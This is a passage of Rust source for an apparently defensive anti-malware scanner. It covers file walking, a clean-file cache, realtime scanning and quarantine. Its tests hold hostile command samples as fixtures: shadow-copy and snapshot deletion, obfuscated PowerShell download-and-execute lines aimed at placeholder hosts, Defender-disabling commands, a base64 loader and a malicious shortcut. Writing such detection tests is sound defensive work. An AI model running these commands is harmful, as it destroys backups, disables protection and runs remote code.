    if let Some(hit) = archive::scan_archive(path, &ext, data, db, depth) {
        return Some(hit);
    }
    // 规则库 / 笔记 / 配置里出现这些命令文本很正常，只有能被执行的脚本才算投放脚本
    let scriptish = SCRIPT_EXTS.contains(&ext.as_str()) || data.starts_with(b"#!") || ext.is_empty();
    if scriptish {
        if let Some(sig) = script_signature(path, &data) {
            return Some((sig, Engine::Signature));
        }
        if let Some(sig) = ransom::script_encryptor(&strip_comments(&ext, data)) {
            return Some((sig, Engine::Heuristic));
        }
    }
    if let Some(sig) = persist::launch_item(path, data) {
        return Some((sig, Engine::Heuristic));
    }
    if let Some(sig) = persist::startup_script(path, data) {
        return Some((sig, Engine::Heuristic));
    }
    if let Some(sig) = ransom::note_file(path, &ext, data) {
        return Some((sig, Engine::Heuristic));
    }
    if let Some(sig) = disguise_signature(path) {
        return Some((sig, Engine::Heuristic));
    }
    None
}

// ---------------------------------------------------------------- 扫描目标与遍历

fn home() -> PathBuf {
    platform::paths::home_dir()
}

/// 各扫描方式的起点目录（不存在的会被跳过）
pub fn targets(mode: &ScanMode) -> Vec<PathBuf> {
    let h = home();
    let mut v = match mode {
        ScanMode::Custom(p) => return p.clone(),
        ScanMode::Quick => {
            let mut v = vec![h.join("Downloads"), h.join("Desktop"), h.join("Documents"), std::env::temp_dir()];
            v.extend(platform::paths::quick_scan_extra_dirs(&h));
            v
        }
        ScanMode::Full => {
            let mut v = vec![h.clone()];
            v.extend(platform::paths::full_scan_extra_dirs());
            v
        }
    };
    v.retain(|p| p.exists());
    v.dedup();
    v
}

/// 遍历时跳过的目录：系统只读区、包管理缓存、隔离区自身
fn skip_dir(path: &Path) -> bool {
    let s = path.to_string_lossy().to_ascii_lowercase().replace('\\', "/");
    const SKIP: &[&str] = &[
        "/system/volumes",
        "/library/caches",
        ".photoslibrary",
        "/library/containers/com.apple.",
        "/.trash",
        "/node_modules/.cache",
        "/.git/objects",
        "/.cargo/registry",
        "/.rustup",
        "/windows/winsxs",
        "/$recycle.bin",
        "/system volume information",
        "ransom-guard/quarantine",
        "ransomguard/quarantine",
    ];
    SKIP.iter().any(|p| s.contains(p)) || in_quarantine(path) || trust::in_trusted_dir(path)
}

/// 隔离区自身（隔离副本含原恶意内容，扫描它会递归隔离）
fn in_quarantine(path: &Path) -> bool {
    let root = crate::engine::respond::remediate::quarantine_root();
    if path.starts_with(&root) {
        return true;
    }
    // 只在路径可能经过符号链接（/tmp → /private/tmp 等）时才做一次 realpath
    let Ok(real_root) = std::fs::canonicalize(&root) else { return false };
    if real_root == root {
        return false;
    }
    path.starts_with(&real_root)
        || std::fs::canonicalize(path).is_ok_and(|p| p.starts_with(&real_root))
}

/// 云盘占位文件（iCloud / OneDrive 按需下载）：读取会触发整份下载，扫描时跳过
fn is_cloud_placeholder(meta: &std::fs::Metadata) -> bool {
    platform::fs::is_cloud_placeholder(meta)
}

// ---------------------------------------------------------------- 增量缓存

/// 引擎版本：特征 / 判定逻辑变化时递增，旧缓存整体作废
const ENGINE_VERSION: u32 = 9;
const CACHE_MAGIC: &[u8; 8] = b"RGSCAN01";
/// 缓存条目上限（每条 8 字节）
const CACHE_MAX: usize = 4_000_000;

/// 已确认干净的文件指纹集合：路径 + 长度 + 修改 / 变更时间 + inode 任一变化都会重新检查
pub struct CleanCache {
    fingerprint: u64,
    old: HashSet<u64>,
    fresh: Mutex<Vec<u64>>,
}

fn fnv(h: &mut u64, bytes: &[u8]) {
    for b in bytes {
        *h ^= *b as u64;
        *h = h.wrapping_mul(0x100_0000_01b3);
    }
}

fn file_key(path: &Path, meta: &std::fs::Metadata) -> u64 {
    let mut h = 0xcbf2_9ce4_8422_2325u64;
    fnv(&mut h, path.as_os_str().as_encoded_bytes());
    fnv(&mut h, &meta.len().to_le_bytes());
    let mtime = meta
        .modified()
        .ok()
        .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
        .map(|d| d.as_nanos() as u64)
        .unwrap_or(0);
    fnv(&mut h, &mtime.to_le_bytes());
    // 平台身份字段：unix 为 ctime + inode，Windows 为创建 / 写入 / NTFS ChangeTime（FNV 逐字节，与分次喂入等价）
    fnv(&mut h, &platform::fs::change_stamp(path, meta));
    h
}

fn db_fingerprint(db: &VirusDb) -> u64 {
    let mut h = 0xcbf2_9ce4_8422_2325u64;
    fnv(&mut h, &ENGINE_VERSION.to_le_bytes());
    fnv(&mut h, db.version.as_bytes());
    fnv(&mut h, db.updated_at.as_bytes());
    fnv(&mut h, &(db.hashes.len() as u64).to_le_bytes());
    fnv(&mut h, &(db.bulk.len() as u64).to_le_bytes());
    fnv(&mut h, &(db.rules.len() as u64).to_le_bytes());
    fnv(&mut h, &yara::status().fingerprint.to_le_bytes());
    h
}

fn cache_path() -> PathBuf {
    crate::config::config_dir().join("scan_cache.bin")
}

impl CleanCache {
    /// 读取缓存；病毒库或引擎版本变化时返回空缓存
    pub fn load(db: &VirusDb) -> Self {
        let fingerprint = db_fingerprint(db);
        let mut old = HashSet::new();
        if let Ok(bytes) = std::fs::read(cache_path()) {
            if bytes.len() >= 16 && &bytes[..8] == CACHE_MAGIC && bytes[8..16] == fingerprint.to_le_bytes() {
                old.reserve((bytes.len() - 16) / 8);
                for c in bytes[16..].chunks_exact(8) {
                    old.insert(u64::from_le_bytes(c.try_into().unwrap()));
                }
            }
        }
        Self { fingerprint, old, fresh: Mutex::new(Vec::new()) }
    }

    pub fn empty(db: &VirusDb) -> Self {
        Self { fingerprint: db_fingerprint(db), old: HashSet::new(), fresh: Mutex::new(Vec::new()) }
    }

    pub fn len(&self) -> usize {
        self.old.len()
    }

    pub fn is_empty(&self) -> bool {
        self.old.is_empty()
    }

    fn contains(&self, key: u64) -> bool {
        self.old.contains(&key)
    }

    /// 写回：本轮确认干净的文件优先，再补上本轮没走到的旧条目（快速扫描不会冲掉全盘结果）
    pub fn save(&self, replace: bool) {
        let fresh = self.fresh.lock().unwrap();
        let mut all: Vec<u64> = fresh.clone();
        if !replace {
            let fresh_set: HashSet<u64> = fresh.iter().copied().collect();
            all.extend(self.old.iter().copied().filter(|k| !fresh_set.contains(k)));
        }
        all.truncate(CACHE_MAX);
        let mut out = Vec::with_capacity(16 + all.len() * 8);
        out.extend_from_slice(CACHE_MAGIC);
        out.extend_from_slice(&self.fingerprint.to_le_bytes());
        for k in all {
            out.extend_from_slice(&k.to_le_bytes());
        }
        let path = cache_path();
        if let Some(dir) = path.parent() {
            let _ = std::fs::create_dir_all(dir);
        }
        let tmp = path.with_extension("tmp");
        if std::fs::write(&tmp, out).is_ok() {
            let _ = std::fs::rename(&tmp, &path);
        }
    }
}

/// 扫描（阻塞，适合在后台线程运行），不使用增量缓存
pub fn scan(mode: &ScanMode, db: &VirusDb, trusted: &HashSet<String>, progress: &Progress) -> Report {
    scan_with(mode, db, trusted, progress, None)
}

/// 扫描并使用 / 更新增量缓存：上次确认干净且未改动的文件不再读取
pub fn scan_cached(mode: &ScanMode, db: &VirusDb, trusted: &HashSet<String>, progress: &Progress) -> Report {
    let cache = CleanCache::load(db);
    let report = scan_with(mode, db, trusted, progress, Some(&cache));
    if !report.cancelled || report.checked > 0 {
        cache.save(matches!(mode, ScanMode::Full) && !report.cancelled);
    }
    report
}

struct Walk<'a> {
    db: &'a VirusDb,
    trusted: &'a HashSet<String>,
    progress: &'a Progress,
    cache: Option<&'a CleanCache>,
    seen: Mutex<HashSet<PathBuf>>,
    found: Mutex<Vec<Detection>>,
    scanned: AtomicU64,
    checked: AtomicU64,
    cached: AtomicU64,
    cancelled: AtomicBool,
}

impl Walk<'_> {
    fn stop(&self) -> bool {
        if self.progress.cancel.load(Ordering::Relaxed) {
            self.cancelled.store(true, Ordering::Relaxed);
            return true;
        }
        false
    }

    fn file(&self, path: &Path, meta: &std::fs::Metadata) {
        self.scanned.fetch_add(1, Ordering::Relaxed);
        self.progress.scanned.fetch_add(1, Ordering::Relaxed);
        let len = meta.len();
        if !is_candidate(path, len) || is_cloud_placeholder(meta) {
            return;
        }
        self.checked.fetch_add(1, Ordering::Relaxed);
        self.progress.checked.fetch_add(1, Ordering::Relaxed);
        let key = self.cache.map(|_| file_key(path, meta));
        if let (Some(c), Some(k)) = (self.cache, key) {
            if c.contains(k) {
                self.cached.fetch_add(1, Ordering::Relaxed);
                c.fresh.lock().unwrap().push(k);
                return;
            }
        }
        match scan_known(path, len, self.db, self.trusted) {
            Some(d) => {
                self.progress.found.fetch_add(1, Ordering::Relaxed);
                self.found.lock().unwrap().push(d);
            }
            None => {
                if let (Some(c), Some(k)) = (self.cache, key) {
                    c.fresh.lock().unwrap().push(k);
                }
            }
        }
    }

    fn dir<'s>(&'s self, scope: &rayon::Scope<'s>, dir: PathBuf) {
        if self.stop() || skip_dir(&dir) {
            return;
        }
        if let Ok(mut cur) = self.progress.current.try_lock() {
            *cur = dir.display().to_string();
        }
        let Ok(entries) = std::fs::read_dir(&dir) else { return };
        let mut files = Vec::new();
        for entry in entries.flatten() {
            let Ok(ft) = entry.file_type() else { continue };
            if ft.is_dir() {
                let path = entry.path();
                if self.seen.lock().unwrap().insert(path.clone()) {
                    scope.spawn(move |s| self.dir(s, path));
                }
            } else if ft.is_file() {
                files.push(entry);
            }
        }
        for entry in files {
            if self.stop() {
                return;
            }
            if let Ok(meta) = entry.metadata() {
                self.file(&entry.path(), &meta);
            }
        }
    }
}

/// 扫描线程数：I/O 与哈希混合负载，略多于核数能把磁盘队列填满
fn scan_threads() -> usize {
    std::thread::available_parallelism().map(|n| n.get()).unwrap_or(4).clamp(2, 16) + 2
}

fn scan_with(
    mode: &ScanMode,
    db: &VirusDb,
    trusted: &HashSet<String>,
    progress: &Progress,
    cache: Option<&CleanCache>,
) -> Report {
    let t0 = Instant::now();
    let walk = Walk {
        db,
        trusted,
        progress,
        cache,
        seen: Mutex::new(HashSet::new()),
        found: Mutex::new(Vec::new()),
        scanned: AtomicU64::new(0),
        checked: AtomicU64::new(0),
        cached: AtomicU64::new(0),
        cancelled: AtomicBool::new(false),
    };
    let roots = targets(mode);
    let run = || {
        rayon::scope(|scope| {
            for root in roots {
                if walk.stop() {
                    break;
                }
                let Ok(meta) = std::fs::symlink_metadata(&root) else { continue };
                if meta.is_file() {
                    walk.file(&root, &meta);
                } else if meta.is_dir() && walk.seen.lock().unwrap().insert(root.clone()) {
                    let w = &walk;
                    scope.spawn(move |s| w.dir(s, root));
                }
            }
        })
    };
    match rayon::ThreadPoolBuilder::new()
        .num_threads(scan_threads())
        .thread_name(|i| format!("rg-scan-{i}"))
        .build()
    {
        Ok(pool) => pool.install(run),
        Err(_) => run(),
    }
    let mut detections = walk.found.into_inner().unwrap();
    detections.sort_by(|a, b| b.severity.weight().cmp(&a.severity.weight()).then_with(|| a.path.cmp(&b.path)));
    let report = Report {
        detections,
        scanned: walk.scanned.load(Ordering::Relaxed),
        checked: walk.checked.load(Ordering::Relaxed),
        cached: walk.cached.load(Ordering::Relaxed),
        elapsed: t0.elapsed(),
        cancelled: walk.cancelled.load(Ordering::Relaxed) || progress.cancel.load(Ordering::Relaxed),
    };
    progress.done.store(true, Ordering::Relaxed);
    report
}

// ---------------------------------------------------------------- 信任名单

/// 用户信任（误报放行）的文件 SHA-256
pub fn load_trusted() -> HashSet<String> {
    trust::hashes()
}

/// 加入信任区（按文件指纹）
pub fn trust(sha256: &str) -> Result<(), String> {
    trust::trust_file(sha256, "")
}

// ---------------------------------------------------------------- 处置

/// 隔离检出文件（可从隔离区恢复）
pub fn quarantine(d: &Detection) -> Result<String, String> {
    // 启动脚本植入：注释掉恶意行即可，隔离整个 .zshrc / crontab 会让用户丢掉全部配置
    if d.name == "Persist.Startup.Implant" {
        return persist::neutralize(&d.path);
    }
    crate::engine::respond::remediate::quarantine_file(&d.path, &format!("{} · {}", d.name, d.detail))
        .map(|item| format!("已隔离（编号 {}，可在隔离区恢复）", item.id))
}

/// 检出来源（写进告警详情）
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Source {
    Realtime,
    Manual,
    Scheduled,
    Removable,
}

impl Source {
    fn label(self) -> &'static str {
        match self {
            Source::Realtime => "实时防护（文件落地即扫描）",
            Source::Manual => "手动扫描",
            Source::Scheduled => "定时查杀",
            Source::Removable => "外接磁盘接入自动查杀",
        }
    }
}

/// 记录检出并按设置自动隔离；返回处置说明
pub fn handle(shared: &Arc<Mutex<Shared>>, d: &Detection, source: Source) -> String {
    let (may_act, demo) = {
        let s = shared.lock().unwrap();
        (
            s.settings.shield_enabled && s.settings.auto_quarantine && !crate::services::trial::restricted(),
            s.settings.demo,
        )
    };
    let action = if demo {
        "演示模式：未隔离".to_string()
    } else if may_act {
        quarantine(d).unwrap_or_else(|e| format!("隔离失败: {e}"))
    } else {
        "未隔离（自动隔离已关闭或防护暂停），请手动处理".to_string()
    };
    let mut s = shared.lock().unwrap();
    let id = s.raise_tagged(
        d.severity,
        "查杀",
        &format!("恶意文件: {}", d.name),
        &format!(
            "{} | {} | 引擎: {} | 家族: {} | SHA-256: {} | {}",
            d.path.display(),
            d.detail,
            d.engine.label(),
            d.family,
            d.sha256,
            source.label()
        ),
        None,
        None,
        format!("scan:{}:{}", d.sha256, d.path.display()),
        vec!["T1204".into()],
    );
    if let Some(id) = id {
        s.set_alert_auto_action(id, &action);
    }
    s.log(format!("查杀: {} {} → {}", d.name, d.path.display(), action));
    action
}

// ---------------------------------------------------------------- 实时防护

struct Realtime {
    tx: std::sync::mpsc::SyncSender<PathBuf>,
}

fn realtime(shared: &Arc<Mutex<Shared>>) -> &'static Realtime {
    static RT: OnceLock<Realtime> = OnceLock::new();
    RT.get_or_init(|| {
        let (tx, rx) = std::sync::mpsc::sync_channel::<PathBuf>(4096);
        let shared = shared.clone();
        std::thread::Builder::new()
            .name("rg-scan-realtime".into())
            .spawn(move || realtime_loop(shared, rx))
            .ok();
        Realtime { tx }
    })
}

fn realtime_loop(shared: Arc<Mutex<Shared>>, rx: std::sync::mpsc::Receiver<PathBuf>) {
    // 同一文件同一版本（长度 + 修改时间）只扫一次
    let mut done: VecDeque<(PathBuf, u64, SystemTime)> = VecDeque::new();
    let mut trusted = load_trusted();
    let mut trusted_at = Instant::now();
    while let Ok(first) = rx.recv() {
        // 写入中的文件稍后会有新的修改事件：等一小会儿，把这段时间到达的事件一次取空、去重后再扫
        std::thread::sleep(Duration::from_millis(150));
        let mut batch = vec![first];
        while let Ok(p) = rx.try_recv() {
            if !batch.contains(&p) {
                batch.push(p);
            }
            if batch.len() >= 1024 {
                break;
            }
        }
        for path in batch {
        let Ok(meta) = std::fs::symlink_metadata(&path) else { continue };
        if !meta.is_file() || !is_candidate(&path, meta.len()) {
            continue;
        }
        let ver = (path.clone(), meta.len(), meta.modified().unwrap_or(SystemTime::UNIX_EPOCH));
        if done.contains(&ver) {
            continue;
        }
        done.push_back(ver);
        if done.len() > 2048 {
            done.pop_front();
        }
        if trusted_at.elapsed() > Duration::from_secs(30) {
            trusted = load_trusted();
            trusted_at = Instant::now();
        }
        let db = {
            let s = shared.lock().unwrap();
            if !s.settings.shield_enabled || !s.settings.realtime_scan {
                continue;
            }
            s.virus.clone()
        };
        if let Some(d) = scan_file(&path, &db, &trusted) {
            handle(&shared, &d, Source::Realtime);
        }
        }
    }
}

/// 文件监控回调：新落地 / 被修改的文件交给实时扫描线程（不阻塞监控线程）
pub fn on_access(shared: &Arc<Mutex<Shared>>, path: &Path) {
    if crate::engine::respond::rollback::is_rollback_artifact(path) || skip_dir(path) {
        return;
    }
    let _ = realtime(shared).tx.try_send(path.to_path_buf());
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tmp(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("rg-scan-{}-{name}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        d
    }

    #[test]
    fn eicar_is_detected_with_trailing_whitespace_only() {
        let d = tmp("eicar");
        let p = d.join("eicar.com");
        std::fs::write(&p, [eicar(), b"\r\n".as_slice()].concat()).unwrap();
        let hit = scan_file(&p, &VirusDb::default(), &HashSet::new()).expect("eicar()");
        assert_eq!(hit.name, "EICAR-Test-File");
        // 嵌在其它内容中的 eicar() 串不算（规范要求文件以它开头）
        let q = d.join("note.txt");
        std::fs::write(&q, [b"see: ".as_slice(), eicar()].concat()).unwrap();
        assert!(scan_file(&q, &VirusDb::default(), &HashSet::new()).is_none());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn trusted_hash_is_skipped() {
        let d = tmp("trust");
        let p = d.join("eicar.txt");
        std::fs::write(&p, eicar()).unwrap();
        let mut t = HashSet::new();
        t.insert(sha256_hex(eicar()));
        assert!(scan_file(&p, &VirusDb::default(), &t).is_none());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn ransom_dropper_scripts_are_detected() {
        let d = tmp("dropper");
        let bat = d.join("run.bat");
        std::fs::write(&bat, "@echo off\r\nvssadmin  Delete Shadows /all /quiet\r\nbcdedit /set {default} recoveryenabled No\r\n").unwrap();
        let hit = scan_file(&bat, &VirusDb::default(), &HashSet::new()).expect("dropper");
        assert_eq!(hit.severity, Severity::Critical);
        assert!(hit.detail.contains("vssadmin delete shadows"), "{}", hit.detail);
        // 插入符 / 反引号混淆
        let cmd = d.join("x.cmd");
        std::fs::write(&cmd, "v^s^s^a^d^m^i^n delete sh^adows /all /quiet").unwrap();
        assert!(scan_file(&cmd, &VirusDb::default(), &HashSet::new()).is_some());
        let ps = d.join("y.ps1");
        std::fs::write(&ps, "i`ex (New-Object Net.WebC`lient).Downloa`dString('http://x')").unwrap();
        assert!(scan_file(&ps, &VirusDb::default(), &HashSet::new()).is_some());
        let sh = d.join("wipe.sh");
        std::fs::write(&sh, "#!/bin/sh\nfor s in $(tmutil listlocalsnapshots /); do tmutil deletelocalsnapshots $s; done\n").unwrap();
        assert!(scan_file(&sh, &VirusDb::default(), &HashSet::new()).is_some());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn powershell_download_execute_needs_both_halves() {
        let d = tmp("ps");
        let bad = d.join("a.ps1");
        std::fs::write(&bad, "IEX (New-Object Net.WebClient).DownloadString('http://x/y')").unwrap();
        assert_eq!(scan_file(&bad, &VirusDb::default(), &HashSet::new()).unwrap().name, "Trojan.Downloader.PowerShell");
        // 只下载不执行（常见运维脚本）不报
        let ok = d.join("b.ps1");
        std::fs::write(&ok, "(New-Object Net.WebClient).DownloadFile('https://x/setup.msi', \"$env:TEMP\\setup.msi\")").unwrap();
        assert!(scan_file(&ok, &VirusDb::default(), &HashSet::new()).is_none());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn disguised_executables_are_flagged_but_normal_names_are_not() {
        let d = tmp("disguise");
        let p = d.join("发票.pdf.exe");
        std::fs::write(&p, vec![b'M', b'Z', 0, 0].repeat(4000)).unwrap();
        let hit = scan_file(&p, &VirusDb::default(), &HashSet::new()).unwrap();
        assert_eq!(hit.name, "Heur.Disguise.DoubleExt");
        assert_eq!(hit.family, "伪装成文档的可执行文件");
        for ok in ["setup.exe", "report.v2.pdf", "archive.tar.gz", "node.js"] {
            assert!(disguise_signature(Path::new(ok)).is_none(), "{ok}");
        }
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn virus_db_hash_hit() {
        let d = tmp("hash");
        let p = d.join("tool.exe");
        let body = b"MZ fake but hashed".to_vec();
        std::fs::write(&p, &body).unwrap();
        let mut db = VirusDb::default();
        db.hashes.insert(
            sha256_hex(&body),
            crate::domain::VirusHashEntry { family: "LockBit".into(), severity: "Critical".into(), tags: vec!["ransomware".into()] },
        );
        let hit = scan_file(&p, &db, &HashSet::new()).unwrap();
        assert_eq!(hit.engine, Engine::VirusDb);
        assert_eq!(hit.severity, Severity::Critical);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn av_tamper_and_loader_scripts_are_detected() {
        let d = tmp("tamper");
        let ps = d.join("setup.ps1");
        std::fs::write(&ps, "Add-MpPreference -ExclusionPath \"$env:LOCALAPPDATA\\App\"\nStart-Process app.exe").unwrap();
        assert_eq!(scan_file(&ps, &VirusDb::default(), &HashSet::new()).unwrap().name, "Trojan.DefenseEvasion.AvTamper");
        let bat = d.join("Launcher.bat");
        std::fs::write(&bat, "start luajit.exe uix.txt\r\n").unwrap();
        assert_eq!(scan_file(&bat, &VirusDb::default(), &HashSet::new()).unwrap().name, "Trojan.Loader.LuaJIT");
        let stdin = d.join("run.ps1");
        std::fs::write(&stdin, "$s=[Console]::In.ReadToEnd(); iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($s)))").unwrap();
        assert!(scan_file(&stdin, &VirusDb::default(), &HashSet::new()).is_some());
        let _ = std::fs::remove_dir_all(&d);
    }

    fn tiny_pe() -> Vec<u8> {
        let mut pe = vec![0u8; 0x200];
        pe[0] = b'M';
        pe[1] = b'Z';
        pe[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe
    }

    #[test]
    fn image_with_appended_executable_is_detected() {
        let d = tmp("appended");
        let mut png = b"\x89PNG\r\n\x1a\n".to_vec();
        png.extend(vec![7u8; 6000]);
        png.extend(b"\0\0\0\0IEND\xaeB`\x82");
        let clean = d.join("ok.png");
        std::fs::write(&clean, &png).unwrap();
        assert!(scan_file(&clean, &VirusDb::default(), &HashSet::new()).is_none());
        // 只有 MZ 但不是有效 PE（压缩数据偶然出现）不报
        let mut noise = png.clone();
        noise.extend(b"MZ garbage that is not a pe header at all..................................");
        let n = d.join("noise.png");
        std::fs::write(&n, &noise).unwrap();
        assert!(scan_file(&n, &VirusDb::default(), &HashSet::new()).is_none());
        png.extend(tiny_pe());
        let bad = d.join("cache.png");
        std::fs::write(&bad, &png).unwrap();
        assert_eq!(scan_file(&bad, &VirusDb::default(), &HashSet::new()).unwrap().name, "Trojan.Dropper.AppendedPE");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn unique_binary_strings_are_matched_only_in_executables() {
        let d = tmp("binsig");
        let mut exe = tiny_pe();
        exe.extend(b"..");
        exe.extend(&binary_sigs()[0].2);
        exe.extend(b"..");
        exe.resize(8000, 0);
        let p = d.join("GameuxInstallHelper.dll");
        std::fs::write(&p, &exe).unwrap();
        let hit = scan_file(&p, &VirusDb::default(), &HashSet::new()).unwrap();
        assert_eq!(hit.severity, Severity::Critical);
        // 同样的字符串出现在文本文件里（例如本报告的笔记）不报
        let note = d.join("notes.md");
        let line = [b"export ".as_slice(), &binary_sigs()[0].2, b"\n"].concat();
        std::fs::write(&note, line.repeat(100)).unwrap();
        assert!(scan_file(&note, &VirusDb::default(), &HashSet::new()).is_none());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn command_text_in_data_files_is_not_a_dropper() {
        let d = tmp("datafp");
        // 规则库 / 笔记里写着这些命令很正常（本项目自己的 rules/macos/command.yaml 曾被误报）
        let rule = d.join("command.yaml");
        std::fs::write(&rule, "- pattern: \"tmutil deletelocalsnapshots\"\n- pattern: \"vssadmin delete shadows\"\n").unwrap();
        assert!(!is_candidate(&rule, 80));
        assert!(scan_file(&rule, &VirusDb::default(), &HashSet::new()).is_none());
        let md = d.join("notes.txt");
        std::fs::write(&md, "排查记录：攻击者执行了 vssadmin delete shadows /all").unwrap();
        assert!(scan_file(&md, &VirusDb::default(), &HashSet::new()).is_none());
        // 同样的内容放进可执行的脚本里照样检出
        let bat = d.join("fix.bat");
        std::fs::write(&bat, "vssadmin delete shadows /all").unwrap();
        assert!(scan_file(&bat, &VirusDb::default(), &HashSet::new()).is_some());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn js_module_names_are_not_double_extension_disguise() {
        let n = |s: &str| disguise_signature(Path::new(s)).map(|x| x.0);
        assert_eq!(n("/p/node_modules/es-iterator-helpers/test/Iterator.zip.js"), None);
        assert_eq!(n("/p/src/lodash.zip.js"), None);
        assert_eq!(n("/p/node_modules/x/report.pdf.js"), None);
        assert_eq!(n("/Users/a/Downloads/发票.pdf.exe").as_deref(), Some("Heur.Disguise.DoubleExt"));
        assert_eq!(n("/Users/a/Downloads/invoice.zip.exe").as_deref(), Some("Heur.Disguise.DoubleExt"));
        assert_eq!(n("/Users/a/Downloads/readme.txt.js").as_deref(), Some("Heur.Disguise.DoubleExt"));
    }

    #[test]
    fn signatures_are_not_stored_in_plain_text() {
        // 编码后的表里找不到明文；解码后与原文一致
        let plain: &[u8] = b"NoManOrWomanIsWorthYourTearsAndTheOneWhoIsWontMakeYouCry";
        assert!(memchr::memmem::find(BINARY_SIGS_ENC[0].2, b"NoManOr").is_none());
        assert_eq!(binary_sigs()[0].2, plain);
        assert!(eicar().starts_with(b"X5O!P%@AP"));
        assert!(recovery_kill().iter().any(|p| p == "vssadmin delete shadows"));
    }

    #[test]
    fn clean_cache_skips_unchanged_files_but_rescans_modified_ones() {
        let d = tmp("cache");
        std::fs::create_dir_all(d.join("sub")).unwrap();
        let tool = d.join("sub/tool.sh");
        std::fs::write(&tool, "#!/bin/sh\necho build ok > /dev/null ;;;\n").unwrap();
        std::fs::write(d.join("a.exe"), tiny_pe()).unwrap();
        let mode = ScanMode::Custom(vec![d.clone()]);
        let db = VirusDb::default();
        let first = CleanCache::empty(&db);
        let r1 = scan_with(&mode, &db, &HashSet::new(), &Progress::new(), Some(&first));
        assert_eq!((r1.checked, r1.cached, r1.detections.len()), (2, 0, 0));
        // 第二轮：两个文件都没动 → 全部免读
        let second = CleanCache {
            fingerprint: first.fingerprint,
            old: first.fresh.lock().unwrap().iter().copied().collect(),
            fresh: Mutex::new(Vec::new()),
        };
        let r2 = scan_with(&mode, &db, &HashSet::new(), &Progress::new(), Some(&second));
        assert_eq!((r2.checked, r2.cached), (2, 2));
        // 把脚本改成等长的投放脚本，并把修改时间回拨成原值：长度与 mtime 都没变，靠 ctime 触发重扫
        let mtime = std::fs::metadata(&tool).unwrap().modified().unwrap();
        std::fs::write(&tool, "#!/bin/sh\ntmutil deletelocalsnapshots /\n").unwrap();
        let _ = std::fs::File::options().write(true).open(&tool).unwrap().set_modified(mtime);
        let r3 = scan_with(&mode, &db, &HashSet::new(), &Progress::new(), Some(&second));
        assert_eq!(r3.cached, 1, "改动过的文件不能走缓存");
        assert_eq!(r3.detections.len(), 1);
        // 病毒库变化 → 指纹不同，旧缓存作废
        let mut db2 = VirusDb::default();
        db2.version = "next".into();
        assert_ne!(db_fingerprint(&db2), db_fingerprint(&db));
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn parallel_walk_finds_everything_in_deep_and_wide_trees() {
        let d = tmp("wide");
        let mut expect = 0;
        for i in 0..40 {
            let sub = d.join(format!("d{i}/x/y"));
            std::fs::create_dir_all(&sub).unwrap();
            for j in 0..25 {
                std::fs::write(sub.join(format!("f{j}.md")), "# doc\n").unwrap();
            }
            if i % 4 == 0 {
                std::fs::write(sub.join("eicar.com"), eicar()).unwrap();
                expect += 1;
            }
        }
        let p = Progress::new();
        let r = scan(&ScanMode::Custom(vec![d.clone()]), &VirusDb::default(), &HashSet::new(), &p);
        assert_eq!(r.detections.len(), expect);
        assert_eq!(r.scanned, 40 * 25 + expect as u64);
        assert_eq!(p.scanned.load(Ordering::Relaxed), r.scanned);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn quarantine_directory_is_never_scanned() {
        let root = crate::engine::respond::remediate::quarantine_root();
        assert!(skip_dir(&root.join("20261223-000000-abcd.bin")));
        assert!(!skip_dir(Path::new("/Users/x/Downloads/a.bin")));
    }

    fn utf16(s: &str) -> Vec<u8> {
        s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect()
    }

    #[test]
    fn malicious_lnk_with_wide_arguments() {
        let mut lnk = vec![0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0];
        lnk.extend(utf16("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"));
        lnk.extend(utf16(" -nop -w hidden -c \"$a='http://x/p';iex(irm $a)\""));
        let s = script_signature(Path::new("/d/报价单.pdf.lnk"), &lnk).expect("应检出");
        assert_eq!(s.0, "Trojan.LNK.PowerShell");
        // 普通快捷方式：只指向程序
        let mut ok = vec![0x4C, 0, 0, 0];
        ok.extend(utf16("C:\\Program Files\\WPS\\wps.exe"));
        assert!(script_signature(Path::new("/d/WPS.lnk"), &ok).is_none());
    }

    #[test]
    fn downloader_rule_precision() {
        // 真实的内存下载执行
        let bad = b"$u='http://x/p.ps1'; iex ((New-Object Net.WebClient).DownloadString($u))";
        assert_eq!(script_signature(Path::new("/d/a.ps1"), bad).unwrap().0, "Trojan.Downloader.PowerShell");
        // 注释里的示例、官方包管理器安装命令、落盘下载（Maven Wrapper）都不报
        assert!(script_signature(Path::new("/d/b.ps1"), b"# iex ((New-Object Net.WebClient).DownloadString('http://x'))\nWrite-Host ok").is_none());
        assert!(script_signature(Path::new("/d/c.ps1"), b"iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))").is_none());
        let mvnw = b"powershell -noprofile \"& {icm -ScriptBlock ([Scriptblock]::Create((Get-Content -Raw '%~f0')))}\"\r\n$webclient = New-Object System.Net.WebClient\r\n$webclient.DownloadFile($url, $dst)";
        assert!(script_signature(Path::new("/d/mvnw.cmd"), mvnw).is_none());
        // 取内容与执行相隔很远（大型打包脚本）不报
        let far = format!("x=s.DownloadString(u);{}iex(y)", "a=b+c;".repeat(900));
        assert!(script_signature(Path::new("/d/main.js"), far.as_bytes()).is_none());
    }

    #[test]
    fn av_tamper_in_dependency_cache_is_ignored() {
        let t = b"Set-MpPreference -DisableRealtimeMonitoring $true";
